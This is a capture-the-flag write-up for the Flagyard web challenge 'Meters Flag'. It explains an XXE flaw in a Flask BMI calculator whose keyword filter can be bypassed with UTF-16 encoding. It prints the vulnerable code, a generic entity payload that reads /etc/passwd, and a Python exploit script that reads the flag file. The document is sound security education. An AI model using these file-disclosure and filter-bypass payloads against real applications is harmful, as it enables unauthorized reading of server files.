---
title: Meters Flag Flagyard Challenge Writeup
description: A writeup for the Flagyard CTF web challenge titled Meters Flag.
author: Koussay Dhifi
categories: [Writeups, WebExploitation]
tags: [WebExploitation, XXE]
mermaid: true
---

## Introduction

This is another easy Flagyard challenge titled [Meters Flag](https://flagyard.com/labs/2/challenges/ae2308ab-85d4-4821-a607-d8b9ebe6f5c4). It is pretty straightforward and about exploiting an XXE vulnerability.

## Recon

We are provided with the Flask source code and the application. First, let's start with a black-box investigation and fill in the missing pieces using the provided code.

### Black Box Investigation

We are provided with the following form to calculate a person's BMI by entering their weight and height.

![Form](../assets/img/MetersFlag/image.png)

If we intercept the traffic using Burp Suite, we realize that the data is being sent in XML, which is interesting, and we can think about a potential XXE vulnerability.

```xml
<data>
    <weight>75</weight>
    <height>175</height>
</data>
```

### Code Source Investigation

When checking the source code, it is a Flask application, and the interesting part is the XML handling.

```py
@app.route('/', methods=['POST'])
def calculate_bmi():
    xml_data = request.data
    
    if b"<!DOCTYPE" in xml_data or b"+ADwAIQ-ENTITY" in xml_data:
        return "I'm watching you *-*"
    
    try:
        parser = etree.XMLParser(resolve_entities=True)
        doc = etree.fromstring(xml_data, parser)
        weight = doc.xpath('//weight/text()')[0]
        height = doc.xpath('//height/text()')[0]

        bmi = calculate_bmi(weight, height)
        bmi_category = get_bmi_category(bmi)

        xml_response = f"<response><height>{height}</height><weight>{weight}</weight><result>BMI: {bmi:.2f} ({bmi_category})</result></response>"

        return xml_response, {'Content-Type': 'application/xml'}

    except etree.XMLSyntaxError as e:
        return 'Invalid XML data', 400
```

So it has some sort of WAF that checks whether `<!DOCTYPE`, which is UTF-8 encoding, exists within the sent XML, or whether `+ADwAIQ-ENTITY`, which is UTF-7 encoding, also exists in the XML.

## Vuln Discovery and Analysis

The defense mechanisms against XXE attacks only check for UTF-8 and UTF-7, so other encodings can bypass this condition. For example, using UTF-16 can bypass it.

XML External Entities (XXE) is a technique for exploiting XML to read external resources or files from the system by using the DTD to define a variable that contains the information we want to disclose.

```xml
<?xml version="1.0" encoding="UTF-8"?>

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">] >

<ProductID> &xxe; </ProductID>
```

Here, we are defining an entity (I call it a variable; no police are here), and you can call it using `&xxe;` so it resolves the content of the file you are pointing to, which, in our case, is `/etc/passwd`.

There is more to this vulnerability besides obfuscation techniques; one of them is what we will see in this writeup. However, you need to keep a few things in mind:

- DTD is used to define the entity, and it starts with `<!DOCTYPE>`.
- The `SYSTEM` keyword within the entity is used to specify which resource we want to fetch data from. In our case, it is a server local file named `/etc/passwd`. It is also possible to fetch from other resources and websites, which makes this an SSRF attack vector.

## Exploitation and Payload

So, basically, we will be using XXE to get the flag within `app/flag.txt`, but with UTF-16 encoding. Either we can use Burp Suite's hackvector or write a custom Python script.

```py
import requests

xml = (
    '<?xml version="1.0" encoding="UTF-16"?>'
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/flag.txt">]>'
    '<data><weight>&xxe;</weight><height>100</height></data>'
)

# .encode('utf-16') automatically prepends the BOM (FF FE)
xml_bytes = xml.encode('utf-16')

r = requests.post(
    "http://k469f5dd54a4520741794a4df8a0664ea.playat.flagyard.com/",
    data=xml_bytes,
    headers={"Content-Type": "application/xml"}
)

print(r.text)
```

We send the request, and since the weight is returned to us in the response, we will get the flag as follows.

```xml
<response>
    <height>100</height>
    <weight>FlagY{GetYourOwn}
    </weight><result>BMI: 0.00 (Underweight)</result>
</response>
```

## Conclusion

That was a nice challenge and a great introduction to XXE for beginners.